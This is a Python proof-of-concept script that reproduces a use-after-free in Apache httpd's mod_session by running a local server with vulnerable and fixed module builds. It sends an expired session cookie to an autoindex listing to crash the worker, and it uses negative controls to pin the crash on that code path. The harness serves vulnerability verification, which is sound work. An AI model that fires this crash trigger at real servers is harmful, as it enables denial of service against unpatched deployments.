#!/usr/bin/env python3
"""ApacheGhost — mod_session expired/undecodable session pool use-after-free.

Drives a real Apache httpd 2.4.x worker with two verbatim builds of mod_session:

  * VULN  — modules/session/mod_session.c from b08afae6 ("175b2a4^"), where an
            expired or undecodable session is zeroed in place and moved to the
            CURRENT request's pool (`zz->pool = r->pool`).
  * FIXED — the same file after the BZ 56052 fix (175b2a4), where the session
            keeps the pool its load/save provider allocated it from.

Attack: mod_autoindex issues one subrequest per directory entry. Session On is
configured only for "*.txt" entries, so the first entry subrequest loads the
cookie and (being expired) "clears" the session into the SUBREQUEST pool. That
pool is destroyed when the subrequest finishes; the session struct itself stays
cached in the main request's notes, still pointing at the freed apr_table_t.
The NEXT entry subrequest loads the same session from the notes and walks the
freed table -> SIGSEGV in the worker.

Two negative controls attribute the crash to that path:
  * a non-expired cookie takes a different branch -> no crash;
  * a one-entry listing has no second subrequest -> no crash.

http.client is used deliberately: poc_gate exports http_proxy=127.0.0.1:1, and
urllib would route our loopback request through that dead proxy.
"""
import http.client
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
BUILD = os.path.join(HERE, "build")
TREE = os.environ.get("HTTPD_TREE", "/home/millie/.cache/apache-build/httpd-2.4.71")
HTTPD = os.environ.get("HTTPD_BIN", os.path.join(TREE, "httpd"))
MODDIR = os.environ.get("HTTPD_MODULES",
                        "/home/millie/.cache/apache-build/prefix/httpd/modules")

BASE_MODULES = {
    "unixd": "mod_unixd.so",
    "authz_core": "mod_authz_core.so",
    "authz_host": "mod_authz_host.so",
    "authn_core": "mod_authn_core.so",
    "mime": "mod_mime.so",
    "log_config": "mod_log_config.so",
    "env": "mod_env.so",
    "setenvif": "mod_setenvif.so",
    "headers": "mod_headers.so",
}
ENTRIES = 20
EXPIRED_COOKIE = "session=key1=foo&expiry=1"  # expiry is microseconds since epoch
VALID_COOKIE = "session=key1=foo"             # no expiry -> no session_clear


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


def setup_tree(work, entries):
    os.makedirs(os.path.join(work, "htdocs", "listing"), exist_ok=True)
    os.makedirs(os.path.join(work, "logs"), exist_ok=True)
    os.makedirs(os.path.join(work, "conf"), exist_ok=True)
    with open(os.path.join(work, "conf", "mime.types"), "w") as f:
        f.write("text/html html htm shtml\ntext/plain txt\n")
    listing = os.path.join(work, "htdocs", "listing")
    for i in range(entries):
        # growing names, so successive subrequests do not reuse the same pool
        # allocations (mirrors upstream test_006_expired_session_subreq.py)
        name = "entry%02d%s.txt" % (i, "x" * (i * 10))
        with open(os.path.join(listing, name), "w") as f:
            f.write("ok\n")


def write_conf(work, port, session_so):
    lines = [
        'ServerRoot "%s"' % work,
        'Listen 127.0.0.1:%d' % port,
        'ServerName localhost',
        'PidFile "%s/logs/httpd.pid"' % work,
        'ErrorLog "%s/logs/error.log"' % work,
        'LogLevel warn',
    ]
    for name, fname in BASE_MODULES.items():
        lines.append('LoadModule %s_module "%s"' % (name, os.path.join(MODDIR, fname)))
    lines.append('LoadModule session_module "%s"' % session_so)
    lines.append('LoadModule session_cookie_module "%s"'
                 % os.path.join(MODDIR, "mod_session_cookie.so"))
    lines.append('LoadModule autoindex_module "%s"' % os.path.join(BUILD, "mod_autoindex.so"))
    lines += [
        'DocumentRoot "%s/htdocs"' % work,
        'TypesConfig "%s/conf/mime.types"' % work,
        '<Directory "%s/htdocs">' % work,
        '  Require all granted',
        '</Directory>',
        '<Directory "%s/htdocs/listing">' % work,
        '  Options +Indexes',
        '  <Files "*.txt">',
        '    Session On',
        '    SessionEnv On',
        '    SessionMaxAge 3600',
        '    SessionCookieName session path=/',
        '  </Files>',
        '</Directory>',
    ]
    path = os.path.join(work, "conf", "httpd.conf")
    with open(path, "w") as f:
        f.write("\n".join(lines) + "\n")
    return path


def wait_port(port, timeout=10.0):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection(("127.0.0.1", port), 0.3):
                return True
        except OSError:
            time.sleep(0.1)
    return False


def request(port, cookie):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
    try:
        conn.request("GET", "/listing/", headers={"Cookie": cookie})
        resp = conn.getresponse()
        return resp.status, resp.read()
    except Exception as e:  # connection reset by the dying worker
        return "EXC:%s" % e, b""
    finally:
        conn.close()


def run_case(label, session_so, cookie, entries, expect_crash):
    work = tempfile.mkdtemp(prefix="apacheghost.", dir="/tmp")
    try:
        setup_tree(work, entries)
        port = free_port()
        conf = write_conf(work, port, session_so)
        proc = subprocess.Popen([HTTPD, "-X", "-d", work, "-f", conf],
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        if not wait_port(port):
            out = b""
            try:
                out = proc.communicate(timeout=5)[0]
            except Exception:
                proc.kill()
            print("[%s] httpd failed to start (rc=%r)" % (label, proc.poll()))
            print(out.decode("utf-8", "replace")[-1500:])
            return False

        status, body = request(port, cookie)
        try:
            rc = proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.terminate()
            proc.wait(timeout=5)
            rc = None
        errlog = ""
        try:
            errlog = open(os.path.join(work, "logs", "error.log")).read()
        except OSError:
            pass
    finally:
        shutil.rmtree(work, ignore_errors=True)

    print("[%s] entries=%d response=%r bytes=%d httpd_rc=%r"
          % (label, entries, status, len(body), rc))

    if expect_crash:
        crashed = (isinstance(rc, int) and rc < 0)  # negative == killed by signal
        if crashed:
            print("[%s] single-process (-X) worker died with signal %d" % (label, -rc))
            print("SESSION-UAF-CRASH: expired cookie in autoindex entry subrequest "
                  "left the cached session pointing at a destroyed pool; the next "
                  "subrequest dereferenced the freed apr_table_t -> SIGSEGV")
            return True
        print("[%s] expected SIGSEGV, got rc=%r" % (label, rc))
        print(errlog[-800:])
        return False

    ok = (rc is None and status == 200)
    if ok:
        print("[%s] HTTP 200, worker alive -> no crash (control passes)" % label)
        return ok
    print("[%s] expected clean 200, got status=%r rc=%r" % (label, status, rc))
    print(errlog[-800:])
    return False


def main():
    for p in (HTTPD, os.path.join(BUILD, "mod_session_vuln.so"),
              os.path.join(BUILD, "mod_session_fixed.so"),
              os.path.join(BUILD, "mod_autoindex.so")):
        if not os.path.exists(p):
            print("missing required artifact: %s" % p)
            return 2

    vuln_so = os.path.join(BUILD, "mod_session_vuln.so")
    fixed_so = os.path.join(BUILD, "mod_session_fixed.so")

    print("-- positive: vulnerable module, expired cookie, 20 entries")
    crash = run_case("VULN", vuln_so, EXPIRED_COOKIE, ENTRIES, True)

    print("-- control A: vulnerable module, non-expired cookie")
    control_cookie = run_case("VULN-VALID-COOKIE", vuln_so, VALID_COOKIE, ENTRIES, False)

    print("-- control B: vulnerable module, expired cookie, only 1 entry")
    control_one = run_case("VULN-ONE-ENTRY", vuln_so, EXPIRED_COOKIE, 1, False)

    print("-- control C: fixed module, expired cookie, 20 entries")
    fixed = run_case("FIXED", fixed_so, EXPIRED_COOKIE, ENTRIES, False)

    print()
    if crash and control_cookie and control_one and fixed:
        print("RESULT: the crash needs (a) the vulnerable clear, (b) an expired "
              "cookie, and (c) a second entry subrequest; the fixed module is clean")
        return 0
    print("RESULT: differential NOT reproduced (crash=%s cookie=%s one=%s fixed=%s)"
          % (crash, control_cookie, control_one, fixed))
    return 1


if __name__ == "__main__":
    sys.exit(main())
